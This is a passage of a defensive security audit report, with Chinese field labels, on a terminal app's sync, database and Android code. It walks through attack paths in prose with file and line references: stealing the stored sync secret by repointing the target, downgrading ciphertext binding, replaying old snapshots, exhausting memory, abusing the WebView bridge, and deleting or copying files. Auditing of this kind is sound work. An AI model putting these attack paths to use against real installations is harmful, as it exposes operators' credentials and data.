- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`backend/database/provider_postgres.go:1014`
- **二次核查**：已确认 · 证据 backend/database/provider_postgres.go:1014
- **攻击者**：P1, a malicious or compromised database server (or P4 for a hostile SQLite file the operator opens), which controls how many rows and how many bytes `SELECT * FROM <table>` returns.
- **到达路径**：the renderer calls App.DumpTable (app_database.go:295) or App.DumpTableToFile (app_database.go:307) -> provider_postgres.go:1014 `conn.QueryContext(ctx, "SELECT "+...+" FROM "+quotedTable)` -> provider_postgres.go:1020-1038 appends every row to one strings.Builder; the identical uncapped loop is at provider_sqlite.go:548/554 and provider_rqlite.go:493/499, and CopyTable (provider_sqlite.go:367, provider_rqlite.go:319) calls the same DumpTable. The only bound is the 10-minute dumpCtx (timeout.go:22).
- **缺失的控制**：no row or byte cap inside the export loop, unlike the ad-hoc path's 10 000-row scan cap (executor.go:26); DumpTableTo's maxRows (provider.go:48) is applied only after `p.DumpTable` has already built the whole string (provider.go:45), so it does not bound memory for these three dialects.
- **影响**：within the 10-minute window a hostile endpoint can make the local backend allocate memory proportional to what it sends, exhausting the process (A8) and dropping live sessions; no data is disclosed and the export must be started by the operator.
- **前置条件**：The operator must start an export (App.DumpTable, app_database.go:295, or DumpTableToFile, :307) against that endpoint.
- **影响面**：own
- **修复方向**：count rows (and bytes) inside the DumpTable loops and stop at a cap, threading maxRows from DumpTableTo/DumpTableToFile into the row loop instead of filtering the finished string.
- **核查理由**：postgresDumpTable's row loop (provider_postgres.go:1014-1038) appends every row to b with no row or byte cap, and the generic DumpTableTo calls p.DumpTable to build the whole string before filterDumpInserts applies maxRows (provider.go:45), so the cap cannot bound memory; no provider overrides DumpTableTo, and the same uncapped loops exist in provider_sqlite.go:548 and provider_rqlite.go:493.
- **修复后验证**：`go test ./backend/database/...`；并确认 §0.2 对应加固未被削弱。

### 模块：backend/sync（8 条）

<a id="x-f5cf4e49b8"></a>
#### X-f5cf4e49b8 Sync target can be repointed through SyncSaveConfig, and the stored sync remote secret is then sent to the new host

- **等级**：高（`high`） · **置信**：high · **类别**：`credential-not-bound-to-target` · **来源步骤**：lifecycle pass
- **位置**：`backend/sync/sync_service.go:226`
- **二次核查**：已确认 · 证据 backend/sync/sync_service.go:226-232 (sink at sync_service.go:797)
- **攻击者**：Any caller of the bound App.SyncSaveConfig: the renderer (script in the webview, a hostile embedded web page or web tab) in the desktop build, and a remote client of the -tags server build, where SyncSaveConfig is in AlwaysAllowed GroupRemote (backend/serverpolicy/methods.go:534,76-82). It controls every field of the SyncConfig argument.
- **到达路径**：App.SyncSaveConfig (app.go:2662) -> SyncService.SaveConfig (backend/sync/sync_service.go:226-232), which writes Backend/Remote/RepoURL/LastSyncedHash/LastSyncedScope verbatim with no requireUnlocked, no s.mu and no comparison against the stored target -> App.SyncTestConnection (app.go:2716) -> SyncService.TestConnection reads the stored secret of the caller-named backend, s.keychain.GetRemoteSecret(config.Backend) (backend/sync/sync_service.go:797) -> newRemoteBackend (backend/sync/sync_service.go:167) -> newWebDAVSessionBackend dials config.Remote.Server with that secret as Password (backend/sync/webdav.go:84-93); the sftp/s3/smb siblings do the same (backend/sync/sftp.go:117-133 uses it as the SSH password) -> the stored sync credential is presented to the attacker's host. Sync() reaches the same sink without a probe (backend/sync/sync_service.go:282-291).
- **缺失的控制**：SaveConfig performs no verification that the sync target it is asked to persist is the target the stored secret belongs to: it has no requireUnlocked, no probe, and no master-password check, unlike the path the design intends for a target change (ConfigureRepoRemote: requireUnlocked at configure_remote.go:21, SetRemoteSecret at 31, Probe at 39, salt/master-password verify at configure_remote.go:108-127). Nothing binds the keychain entry name (remoteSecretKey, keychain.go:116-131) to the server it was entered for.
- **影响**：The stored sync remote credential - the WebDAV/SFTP/SMB password or the S3 secret key - is sent to a host the caller names, where it can be read out of the Basic-auth header or the SSH userauth request. That value is otherwise never exposed: SyncConfig carries no secret field (backend/sync/sync_config.go:92-135) and no binding returns it, so this is the only route that makes the renderer or a remote client learn it. Every later push is also redirected to the attacker's server, handing over the full config ciphertext plus the salt for an offline attack on the master password; in the server build, where sync metadata is process-global (reported as F-ac20359605), a target written by one tenant's client is read by another tenant's worker, which then sends its own stored secret to that host.
- **前置条件**：A snapshot sync backend (webdav/sftp/s3/smb) configured with a stored secret, and a caller able to invoke SyncSaveConfig/SyncTestConnection/SyncNow.
- **影响面**：other-users
- **修复方向**：In SaveConfig, load the stored config and reject any write that changes Backend, Remote or RepoURL (and, for snapshot mode, LastSyncedHash/LastSyncedScope), returning a user error that points at SyncConfigureRemote/SyncConfigureRepo; take s.mu and call requireUnlocked() on that path. Smallest complete form: the target fields become write-once outside the configure flows.
- **核查理由**：SaveConfig writes Backend/Remote/RepoURL verbatim with no requireUnlocked, no probe and no comparison with the stored target (sync_service.go:226-232), and TestConnection then reads the caller-named backend's stored secret and dials the caller-named Remote.Server with it (sync_service.go:792-806 via newRemoteBackend/webdav.go:84-93), unlike the intended path ConfigureRepoRemote which demands an unlocked vault, a probe and master-password verification (configure_remote.go:21,31,39,108-127).
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-3b54209ad7"></a>
#### F-3b54209ad7 Hostile sync remote controls the format-version stamp that gates the legacy nil-AAD ciphertext fallback

- **等级**：中（`medium`） · **置信**：high · **类别**：`aad-binding-downgrade` · **来源步骤**：unit review
- **位置**：`backend/sync/crypto.go:191`
- **二次核查**：已确认 · 证据 backend/sync/crypto.go:191-199 (gate) with backend/sync/crypto.go:253-265 (readFormatVersion from the repo dir); backend/sync/snapshot.go:97-107; backend/sync/snapshot_sync.go:149
- **攻击者**：P2, a hostile or compromised sync remote (WebDAV/SFTP/S3/SMB snapshot or git repo), controlling .sync-salt and the ciphertext blobs it serves
- **到达路径**：remote serves .sync-salt without the format=1 line (or format=0) plus ciphertexts moved between file slots -> FetchAll mirrors the salt byte-for-byte into the staging dir (snapshot.go:97-107) / git pull checks out the whitelisted .sync-salt (git.go:137) -> decryptStoresScoped reads readFormatVersion(srcDir) = 0 (crypto.go:382) -> decryptBytes: AAD decrypt fails, formatVersion < 1 so the nil-AAD retry runs (crypto.go:187, 191-199) -> the moved blob is accepted and ImportPlain persists it under the wrong store (crypto.go:403-407); same remote-controlled gate in verifyDecryptionScoped (snapshot_sync.go:405-420) and the git path (sync_service.go:1307)
- **缺失的控制**：The decision to refuse the name-unbound ciphertext form is taken from a value the untrusted remote writes (.sync-salt in the fetched directory), so the name binding that invariant S5-I3 relies on can be switched off by the party it defends against; the fallback should be gated on a locally recorded fact (e.g. a stamp in the device's own sync config written when the repo was created/rotated), not on the remote's salt file.
- **影响**：A hostile remote that holds the operator's existing ciphertexts can place one store's blob into another store's slot undetected; when the operator pulls (empty-local adopt or conflict resolved with 'use remote'), a same-shaped store (e.g. two array-shaped stores) imports another file's content and the operator's saved connections/favorites/tunnels or settings are garbled or emptied (A6), which the stamped form is documented to refuse.
- **前置条件**：The repo has ever carried nil-AAD blobs (the migration path that the fallback exists for), the operator runs a sync/pull (or the remote-controlled manifest hash gap forces one) and the vault is unlocked.
- **影响面**：own
- **修复方向**：Record the ciphertext format version in the local sync config when the repo is created or the password is rotated and consult that local value in decryptBytes/verifyDecryptionScoped instead of (or in addition to) the remote-supplied .sync-salt; a repo first seen locally as v1 must never take the nil-AAD path.
- **核查理由**：The gate that S5-I3 relies on is read from the fetched directory's own .sync-salt, mirrored byte-for-byte by FetchAll 'so the format version declared by the remote survives the fetch', and no locally recorded expected version is consulted anywhere (ReadFormatVersion has no production caller), so the party the binding defends against chooses whether the binding is enforced.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-3b38f0ad19"></a>
#### F-3b38f0ad19 No size bound on objects accepted from the sync git remote; blobs are inflated fully into memory before any password check

- **等级**：中（`medium`） · **置信**：high · **类别**：`unbounded-remote-object-size` · **来源步骤**：unit review
- **位置**：`backend/sync/git.go:339`
- **二次核查**：已确认 · 证据 backend/sync/git.go:339 and backend/sync/git.go:445; backend/sync/sync_service.go:1279; backend/sync/git.go:73, :311-317
- **攻击者**：P2, a hostile or compromised git sync remote, controlling the commits and pack files it serves
- **到达路径**：attacker's repo holds a commit whose scoped file (e.g. connections.json) is a multi-gigabyte highly compressible blob -> CloneOrOpen/Fetch downloads the pack to disk with no limit (git.go:73, 311-317) -> SyncVerifyPassword calls ReadRemoteFile before the master password is verified (sync_service.go:1279) -> file.Contents() decompresses the whole blob into a []byte (git.go:339); the same unbounded read runs in ExtractCommitFilesIn (git.go:445) and on the checked-out .sync-salt via ReadSaltFile (crypto.go:235) and verifyDecryptionScoped (snapshot_sync.go:414)
- **缺失的控制**：No cap on the size of a blob or pack accepted from the remote: the blob size (file.Blob.Size / tree object size) is not compared with a limit before Contents(), and the fetch/clone options set no transfer or object size bound.
- **影响**：One small request during sync (a few MB of pack) makes the local backend allocate until it dies, killing every live session of the operator; with AutoSync the crash repeats on every cycle (A8). A hostile remote also fills the disk under the user config dir with an unbounded pack.
- **前置条件**：Git sync is configured against the hostile repo and a sync runs (manual SyncVerifyPassword or AutoSync).
- **影响面**：own
- **修复方向**：Before Contents(), reject any scoped blob whose object size exceeds a fixed cap (a few MB) and read it through io.LimitReader; bound the fetched pack as well (go-git offers no option, so check the on-disk pack size after Fetch and abort/compact when it exceeds the cap).
- **核查理由**：There is no size limit anywhere in backend/sync (no max*Bytes constant, no stat before Contents()), and the unbounded read is on the pre-password path SyncVerifyPassword and in ExtractCommitFilesIn, so the amount of memory and disk is chosen by the remote.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-629d681344"></a>
#### X-629d681344 Snapshot sync silently adopts a replayed older remote snapshot, resurrecting deleted or rotated config

- **等级**：中（`medium`） · **置信**：high · **类别**：`stale-state-accepted` · **来源步骤**：lifecycle pass
- **位置**：`backend/sync/snapshot_sync.go:98`
- **二次核查**：已确认 · 证据 backend/sync/snapshot_sync.go:98 (silent pull branch), backend/sync/snapshot.go:130 (blob written unverified)
- **攻击者**：P2, the sync snapshot backend (WebDAV/SFTP/S3/SMB server) once it is malicious or compromised; it controls manifest.json, .sync-salt, the ciphertext blobs and every response. It needs no key, because it replays a snapshot it already holds.
- **到达路径**：The device records LastSyncedHash H2 after its last successful sync (setLastSyncedHash, backend/sync/snapshot_sync.go:389) -> the backend serves an older but genuine snapshot whose manifest hashes fold to H1 (Head, backend/sync/snapshot.go:66-77; the per-file hash claim is attacker-chosen) -> syncSnapshot reads last = H2 and remoteHash = H1 (backend/sync/snapshot_sync.go:53,58) -> the case at backend/sync/snapshot_sync.go:98 matches (localHash == last, remoteHash != last) and takes the 'only remote changed' branch with no dialog -> pullSnapshot (backend/sync/snapshot_sync.go:100,137) -> FetchAll writes the old blobs without checking them against manifest.FileHashes (backend/sync/snapshot.go:113-131) -> decryptStoresScoped imports the old plaintext through each store's ImportPlain (backend/sync/crypto.go:378) and the anchor is re-recorded as the attacker's hash (backend/sync/snapshot_sync.go:389).
- **缺失的控制**：No anti-rollback state: the remote manifest's Version is compared only with the version this process just uploaded (backend/sync/snapshot_sync.go:267) and never with a persisted last-synced version, SyncConfig has no such field (backend/sync/sync_config.go:92-135), and the fetched ciphertext is not verified against the plaintext hash the manifest claims for it (backend/sync/snapshot.go:113-131).
- **影响**：A compromised sync backend silently reverts the device's synced configuration to a state it chooses: a connection the operator deleted comes back with its stored password and credentials, an identity or key that was removed returns, and a rotated connection or proxy credential reverts to the old value that the attacker has seen. The change is a silent pull, so no conflict dialog or prompt is shown, and the local LastSyncedHash is overwritten so the reverted state becomes the new agreed base. This is exactly threat-model item W10 for surface S5, whose listed invariants cover the manifest name whitelist but not snapshot freshness.
- **前置条件**：A compromised or malicious sync backend, an idle local side (localHash == LastSyncedHash) and an older snapshot still encrypted under the current sync key; sync must be unlocked (requireUnlocked).
- **影响面**：own
- **修复方向**：Persist the fetched snapshot Version (or UpdatedAt) next to LastSyncedHash and treat a manifest that is not strictly newer as a conflict instead of a pull; in FetchAll, hash each fetched blob's decrypted plaintext and reject the fetch when it does not equal manifest.FileHashes[name].
- **核查理由**：The only freshness check is the manifest Version compared with the version this process just uploaded (snapshot_sync.go:267); nothing compares it with a persisted value, and FetchAll writes the fetched blobs without checking them against manifest.FileHashes, so the pull at snapshot_sync.go:98 imports attacker-chosen age with no prompt. This is exactly threat-model item W10 on S5.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="x-0e9891b53e"></a>
#### X-0e9891b53e WebDAV sync fetch reads the whole remote body into memory with no size cap

- **等级**：中（`medium`） · **置信**：high · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：cross-unit pass, round 2
- **位置**：`backend/sync/webdav.go:66`
- **二次核查**：已确认 · 证据 backend/sync/webdav.go:66 (f.sess.GetContent) -> backend/session/webdav_session.go:367 (client.Read) -> gowebdav@v0.13.0 client.go:315-325
- **攻击者**：P2, the sync backend: a WebDAV server the operator configured, when malicious or compromised, which controls the status and body of every GET.
- **到达路径**：sync backend GET response -> backend/sync/webdav.go:66 webdavFS.Get -> backend/session/webdav_session.go:367 GetContent -> gowebdav Client.Read (mod/github.com/studio-b12/gowebdav@v0.13.0/client.go:315) -> buf.ReadFrom(stream) at :325 with no LimitReader -> whole body returned to the snapshot engine at backend/sync/webdav.go:70-77
- **缺失的控制**：A size cap on the response body (io.LimitReader or a Content-Length pre-check) before the bytes are buffered and returned.
- **影响**：A hostile or compromised sync remote answers a manifest or blob GET with a multi-gigabyte body; the backend allocates it whole, then hands it to the decrypt/parse path, so one sync run can exhaust the desktop app's or the shared worker's memory and kill it.
- **前置条件**：The operator has configured a non-git sync backend (webdav/sftp/s3/smb; webdav is the default when backend is empty) whose server is hostile or compromised, and a sync run happens (manual, auto-sync or configure).
- **影响面**：own
- **修复方向**：Read the body through io.LimitReader with the snapshot blob cap in WebDAVSession.GetContent (or use ReadStreamRange with an explicit length) and return an error when the cap is exceeded.
- **核查理由**：Verified end to end: webdavFS.Get calls GetContent, which calls gowebdav Client.Read, and v0.13.0 Read does buf.ReadFrom(stream) with no limit; snapshot.go Head/FetchAll then unmarshal or write the whole body, and there is no io.LimitReader or Content-Length check anywhere in backend/sync.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-95fcf64653"></a>
#### F-95fcf64653 Manifest and blob reads from the sync remote have no size limit before allocation and staging write

- **等级**：低（`low`） · **置信**：medium · **类别**：`missing-size-limit` · **来源步骤**：unit review
- **位置**：`backend/sync/snapshot.go:62`
- **二次核查**：已确认 · 证据 backend/sync/snapshot.go:62, :70, :127-131
- **攻击者**：P2, the sync backend the operator configured (or a network attacker on a plaintext transport), controlling the length of the responses to the manifest and blob requests.
- **到达路径**：Head reads the whole remote manifest into memory (backend/sync/snapshot.go:62) and json.Unmarshal's it (backend/sync/snapshot.go:70); FetchAll does the same per blob (backend/sync/snapshot.go:127) and writes it to the staging directory (backend/sync/snapshot.go:131). The transport returns the entire body as one []byte with no cap — inferred at backend/session/sftp_session.go:1020 (`io.ReadAll`), and no size-limit constant exists anywhere under `backend/`.
- **缺失的控制**：No upper bound on the manifest or blob size (in memory or on disk) before the bytes are read and staged; the whitelist limits only how many names may appear, not how large each response may be.
- **影响**：One oversized response from the configured sync remote exhausts the memory or the temp-disk of the single local backend process (asset A8), stopping sync and the app; repeated on every sync cycle it is a durable denial of service.
- **前置条件**：The operator syncs to that remote and a sync cycle runs (repeated cycles make it durable).
- **影响面**：own
- **修复方向**：Cap the manifest and each blob at a fixed maximum (e.g. a few MB, or a multiple of the largest local store) with an io.LimitReader in the transport shims, and refuse a manifest or blob above it in Head/FetchAll.
- **核查理由**：No size limit exists anywhere under backend/sync, and the transport reads are unbounded (io.ReadAll at sftp_session.go:1023 for SFTP; all Get methods return a single []byte) while snapshot.go stores the whole blob before writing it.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-4030a858e8"></a>
#### F-4030a858e8 Snapshot sync takes the ciphertext AAD format version from the untrusted remote, so the remote can re-enable the legacy nil-AAD decrypt path

- **等级**：低（`low`） · **置信**：high · **类别**：`cryptographic-downgrade` · **来源步骤**：unit review
- **位置**：`backend/sync/snapshot.go:106`
- **二次核查**：已确认 · 证据 backend/sync/snapshot.go:106 (salt mirrored verbatim), backend/sync/snapshot_sync.go:405 (readFormatVersion on the fetch dir), backend/sync/crypto.go:191-194 (fallback gate)
- **攻击者**：P2, the operator-configured sync backend (WebDAV/SFTP/S3/SMB server, or whoever controls those files), which owns the bytes of `.sync-salt` and every blob it serves.
- **到达路径**：remote `.sync-salt` -> FetchAll validates only that the first line is hex and the `format=` line parses (backend/sync/snapshot.go:103) -> mirrored verbatim into the fetch directory (backend/sync/snapshot.go:106) -> verifyDecryptionScoped/decryptStoresScoped read the version from that same directory (backend/sync/snapshot_sync.go:88, backend/sync/snapshot_sync.go:149, backend/sync/snapshot_sync.go:382) -> readFormatVersion (backend/sync/crypto.go:382) -> decryptBytes skips the `formatVersion >= ciphertextFormatVersion` rejection (backend/sync/crypto.go:191) and retries with a nil AAD (backend/sync/crypto.go:194).
- **缺失的控制**：The client never holds its own minimum AAD format version for a snapshot repo; the value that decides whether name binding is enforced is the one the untrusted remote writes, and the local repo's `format=1` stamp is never consulted.
- **影响**：A repo whose pushes already declared format v1 can be downgraded on the fly, so a legacy nil-AAD ciphertext that was never re-encrypted by `reusableCiphertext` can be moved to a different file slot and decrypted there — a config splice (one file rolled back/substituted while the rest stays current) that the name binding exists to prevent. Needs at least one pre-SYNC-P1-1 blob to still exist in the repo, and the gain stays inside the operator's own sync data.
- **前置条件**：At least one legacy nil-AAD blob still exists in the repo, and the operator performs a pull.
- **影响面**：own
- **修复方向**：Store the minimum accepted version locally (or in the sync config) once a push has stamped `format=1`, and pass max(local, remote) to decryptBytes instead of the version parsed out of the fetched `.sync-salt`.
- **核查理由**：FetchAll mirrors the remote salt byte-for-byte after only parsing it, and every decrypt reads the version from that same fetched directory, so the remote-authored `format=` value - not any local minimum - decides whether decryptBytes takes the nil-AAD fallback.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-98bd4afaeb"></a>
#### F-98bd4afaeb WebDAV sync fetch has no size bound: a hostile sync remote can exhaust backend memory or disk

- **等级**：低（`low`） · **置信**：medium · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/sync/webdav.go:66`
- **二次核查**：已确认 · 证据 backend/sync/webdav.go:66-74, backend/session/webdav_session.go:358-367
- **攻击者**：P2, the configured WebDAV sync backend when malicious or compromised; it controls every response body for manifest.json, .sync-salt and the ciphertext blobs.
- **到达路径**：P2 response body -> remoteSnapshotBackend.Head/FetchAll (backend/sync/snapshot.go:62 and :127) -> webdavFS.Get (webdav.go:66) -> WebDAVSession.GetContent (backend/session/webdav_session.go:367) -> gowebdav Client.Read hands back the whole body as one []byte (module v0.13.0 fork is not in the repository; the unbounded buffering is inferred) -> bytes held in memory and written to the staging dir (snapshot.go:131).
- **缺失的控制**：No cap on the size of a resource fetched from the sync remote: GetContent returns whatever the server sends, and nothing in the shim or in FetchAll checks a bound before the bytes are buffered and written.
- **影响**：A malicious or compromised sync backend can make the single local backend process allocate until it is killed, or fill the operator's disk, stopping every live terminal and session (A8); the operator's configured sync remote must be hostile.
- **前置条件**：The operator configures WebDAV sync against that remote; a sync run happens.
- **影响面**：own
- **修复方向**：Bound the fetch: stream the body through io.LimitReader with a fixed cap (for example 1 MiB for the manifest and salt, 64 MiB per blob) and fail the sync run when it is exceeded; place the cap in GetContent or in remoteSnapshotBackend.FetchAll so the sftp, s3 and smb shims share it.
- **核查理由**：This is the same missing control as F-95fcf64653 seen through webdavFS.Get (webdav.go:66 → WebDAVSession.GetContent, webdav_session.go:367) — duplicate reporting, not a separate defect; the gowebdav client that buffers the body is a dependency outside this repository, but the local code already forces the whole body into a []byte and json.Unmarshal with no bound, so the step holds regardless.
- **修复后验证**：`go test ./backend/sync/...`；并确认 §0.2 对应加固未被削弱。

### 模块：build/（打包与平台工程）（7 条）

<a id="f-d59378343d"></a>
#### F-d59378343d JavaScript native bridge is attached to the WebView for every frame, so a cross-origin frame in the webview gets the whole Go binding surface

- **等级**：高（`high`） · **置信**：medium · **类别**：`webview-bridge-origin-confusion` · **来源步骤**：unit review
- **位置**：`build/android/app/src/main/java/com/wails/app/MainActivity.java:301`
- **二次核查**：已确认 · 证据 build/android/app/src/main/java/com/wails/app/MainActivity.java:271,301, build/android/app/src/main/java/com/wails/app/WailsJSBridge.java:39-42, build/android/app/src/main/java/com/wails/app/WailsPath
- **攻击者**：A remote web page rendered in a cross-origin frame inside the app WebView (the built-in browser tab proxies an arbitrary remote page through the loopback web proxy); its JavaScript controls every argument it passes to window.wails
- **到达路径**：frontend/src/components/BrowserTabContent.vue:44 frames the proxy URL for a remote page -> MainActivity.java:218-268 intercepts only requests for host wails.localhost and MainActivity.java:271 hands every other host to super.shouldInterceptRequest, so the foreign document loads in a subframe -> MainActivity.java:301 addJavascriptInterface(new WailsJSBridge(...), "wails") publishes the bridge to all frames of the WebView (platform behaviour, origin is not scoped; inferred step) -> build/android/app/src/main/java/com/wails/app/WailsJSBridge.java:39 invoke()/39 handleMessage forwards the JSON to the Go bindings with no caller-origin check -> the same step is never gated by the navigation gate at MainActivity.java:177, which the code only applies to URLs the client dispatches -> the served document also carries no CSP because build/android/app/src/main/java/com/wails/app/WailsPathHandler.java:55-59 builds its own WebResourceResponse headers and drops the CSP/X-Content-Type-Options that app_csp.go:83 sets, so default-src/frame-src 'self' does not block the frame
- **缺失的控制**：No origin check at the moment the interface is exposed or invoked: addJavascriptInterface at line 301 has no frame/origin scope, WailsJSBridge never verifies the calling frame, and foreign-origin subresources are passed through at line 271 with no frame gate
- **影响**：A hostile page the operator opens in the app's browser tab (or any framed remote content) can call every exported Go binding with the operator's authority: read the credential vault and local files, open saved sessions, run commands and transfers — full native bridge takeover
- **前置条件**：The operator opens the hostile page in the embedded browser tab, and the subframe load is not gated (see holds_if).
- **影响面**：other-users
- **修复方向**：Replace addJavascriptInterface with WebViewCompat.addWebMessageListener(webView, "wails", Set.of("https://wails.localhost"), ...) so the object exists only in app-origin frames, verify the origin in the message handler, and refuse subframe/subresource loads of foreign origins in shouldInterceptRequest
- **核查理由**：`addJavascriptInterface` (MainActivity.java:301) publishes the interface to every frame, WailsJSBridge.invoke/handleMessage (line 39-42 → WailsBridge.handleMessage) forwards the payload to the native Go dispatcher without looking at the calling frame, and the document the WebViewAssetLoader serves carries no CSP because WailsPathHandler builds its own headers, so `default-src 'self'` cannot block the frame. The in-repo half of the path is complete; only the platform's subframe behaviour is outside the repository, so the finding is conditional and rated one level lower.
- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

<a id="f-b85fc96ef2"></a>
#### F-b85fc96ef2 Android backup includes the uniTerm data directory, so terminal recordings, connection metadata and known_hosts leave the app sandbox

- **等级**：中（`medium`） · **置信**：high · **类别**：`backup-inclusion-and-data-exposure` · **来源步骤**：unit review
- **位置**：`build/android/app/src/main/AndroidManifest.xml:28`
- **二次核查**：已确认 · 证据 build/android/app/src/main/AndroidManifest.xml:28-30; build/android/app/src/main/res/xml/backup_rules.xml:6; build/android/app/src/main/res/xml/data_extraction_rules.xml:7,10; backend/store/bootstrap_
- **攻击者**：A party that obtains the handset's Android cloud-backup content or the payload of a device-to-device transfer (a compromised Google account, the receiving device, or an offline copy of the backup); on a debuggable debug build, a local process that can run `adb backup`.
- **到达路径**：AndroidManifest.xml:28-30 enables android:allowBackup="true" and points fullBackupContent/dataExtractionRules at two rule files -> res/xml/backup_rules.xml:6 and res/xml/data_extraction_rules.xml:7,10 exclude only domain="sharedpref" path="wails_secure.xml", so with no <include> element every other domain (file, database) is backed up -> the backend keeps all state under <filesDir>/uniTerm (backend/store/bootstrap_android.go:21-29 DefaultDataDir/ResolveDataDir, backend/session/hostkey_path_android.go:22 known_hosts) including session recordings under the data dir records/ and credentials.meta -> those bytes are uploaded to cloud backup and copied to the transfer target outside the app sandbox.
- **缺失的控制**：No exclusion (and no allowBackup="false") covers the app data directory: nothing excludes domain="file" path="uniTerm/" in either backup_rules.xml or data_extraction_rules.xml, and nothing sets disableIfNoEncryptionCapabilities or kills the restored state.
- **影响**：Connection metadata (host, port, user), plaintext terminal session recordings that may contain secrets the operator typed, and pinned SSH host keys are exposed to the party holding the backup and are restored onto a new installation with no rebinding step. The vault key itself is in the excluded wails_secure.xml, so enc:v1 fields stay undecryptable; the leak is the plaintext state, not the ciphertext.
- **前置条件**：The party obtains the backup (cloud account access, the receiving device, or adb on a debug build); the vault's keychain entry itself is excluded so keychain-mode secrets stay undecryptable.
- **影响面**：own
- **修复方向**：Add `<exclude domain="file" path="uniTerm"/>` to backup_rules.xml and to both `<cloud-backup>` and `<device-transfer>` in data_extraction_rules.xml, or set android:allowBackup="false".
- **核查理由**：allowBackup is true and both rule files exclude only domain=sharedpref path=wails_secure.xml with no <include> list, so domain=file (the <filesDir>/uniTerm data dir used by bootstrap_android.go and hostkey_path_android.go) is backed up and transferred, and no document records a decision to allow that.
- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

<a id="x-c0df818650"></a>
#### X-c0df818650 Android frame bridge plus wails.saveDocument deletes and copies any file the app can reach, without the cache-dir check its sibling handler has

- **等级**：中（`medium`） · **置信**：medium · **类别**：`external-control-of-file-path` · **来源步骤**：chain step
- **位置**：`build/android/app/src/main/java/com/wails/app/MainActivity.java:644`
- **二次核查**：已确认 · 证据 build/android/app/src/main/java/com/wails/app/MainActivity.java:644 (with :659, :690, :694, :705); missing-control sibling at :554
- **成立条件（conditional）**：The Android WebView exposes the injected JavaScript interface to subframes of a foreign origin (platform behaviour outside this repository; see resolution C-1).
- **攻击者**：Script running in a foreign-origin frame of the Android WebView (a remote page the operator opens in the app's embedded browser tab), controlling the tempPath field of window.wails.saveDocument; it needs one interaction with the system save dialog by the operator.
- **到达路径**：link 1 F-d59378343d (build/android/app/src/main/java/com/wails/app/MainActivity.java:301 addJavascriptInterface for every frame; foreign subframes admitted at :271; no CSP because WailsPathHandler.java:55 builds its own headers) -> link 2 F-7177fe7003 (MainActivity.java:644 optString("tempPath") stored unvalidated as pendingSaveTempPath at :659; File.delete() on cancel at :690 and FileInputStream at :694 with File.delete() after the copy) -> result: any file the app's UID can reach is deleted, and any such file's bytes are streamed into the destination the operator picked.
- **缺失的控制**：At link 1 the injected bridge has no origin or frame scope and the document has no CSP. At link 2 there is no canonical-path containment of tempPath, although the sibling serveCaptureFile in the same file (MainActivity.java:554) applies exactly that check before touching a file.
- **影响**：A hostile web page deletes or exfiltrates the operator's most valuable local assets on Android: the credential-vault files and credentials.meta, connection stores, staged exports and terminal recordings. This is the one operation the Go-side grant model cannot block, because the path never passes through Go: the page names the file and the Activity deletes or reads it.
- **前置条件**：The operator opens an attacker-controlled page in the embedded browser tab, and dismisses (or completes) one system save picker: cancel deletes, picking a destination copies-then-deletes.
- **影响面**：own
- **修复方向**：At MainActivity.java:644-659 require new File(tempPath).getCanonicalPath() to start with getCacheDir().getCanonicalPath()+File.separator and to be a regular file before storing it; and replace addJavascriptInterface at :301 with WebViewCompat.addWebMessageListener scoped to the app origin so a foreign frame never gets the object.
- **核查理由**：The missing containment is real (the sibling serveCaptureFile at MainActivity.java:554 applies exactly the canonical-path check that handleSaveDocumentResult omits), so the gain over the granted-file model is arbitrary deletion plus a copy of an arbitrary file; the claimed exfiltration of the vault is not delivered because the destination is chosen by the operator, and the damage stays in the operator's own data, so medium rather than high.
- **同一缺陷的其它位置**：`X-c0df818650 (chain step)`
- **修复后验证**：`（打包配置改动：跑一次 `wails3 build` 或对应 CI job）`；并确认 §0.2 对应加固未被削弱。

<a id="f-0f7016961b"></a>
#### F-0f7016961b Clipboard writes are unmarked, so copied session text is readable by other apps and clipboard sync

- **等级**：低（`low`） · **置信**：medium · **类别**：`clipboard-secret-exposure` · **来源步骤**：unit review
- **位置**：`build/android/app/src/main/java/com/wails/app/WailsBridge.java:383`
- **二次核查**：已确认 · 证据 build/android/app/src/main/java/com/wails/app/WailsBridge.java:383
- **攻击者**：Another app on the device (or an OEM/paired-device clipboard sync service) that reads the system clipboard after the operator copies text out of a uniTerm session.
- **到达路径**：terminal/AI text or an OSC 52 write (frontend ClipboardSetText path) -> Go calls setClipboardText (WailsBridge.java:380) -> ClipboardManager.setPrimaryClip(ClipData.newPlainText("wails", text)) (WailsBridge.java:383) with a default, non-sensitive description -> any app with clipboard access, the Android 13 clipboard preview and device clipboard sync see the value in clear.
- **缺失的控制**：The clip description is never marked sensitive: no ClipDescription EXTRA_IS_SENSITIVE (API 33+) and no expiry/clear of the copied value.
- **影响**：Session content that may contain credentials the operator typed or pasted (asset A4/A1) leaves the app's sandbox through a system-wide buffer without any private marking.
- **前置条件**：The operator copies session text that contains a credential and a viewer or a clipboard history/sync service observes it.
- **影响面**：own
- **修复方向**：Build the clip with a ClipDescription whose extras set EXTRA_IS_SENSITIVE=true on API 33+, and clear or replace the clip after a short timeout when the write was not an explicit operator copy.
- **核查理由**：setPrimaryClip is called with a plain ClipData.newPlainText("wails", text) and the file already has the JSON-safe patterns elsewhere it could reuse (secureError/secureGet), so the sensitive marking is genuinely absent; the gain is narrow because the flag does not stop other apps reading the clipboard, only the preview and history/sync capture.
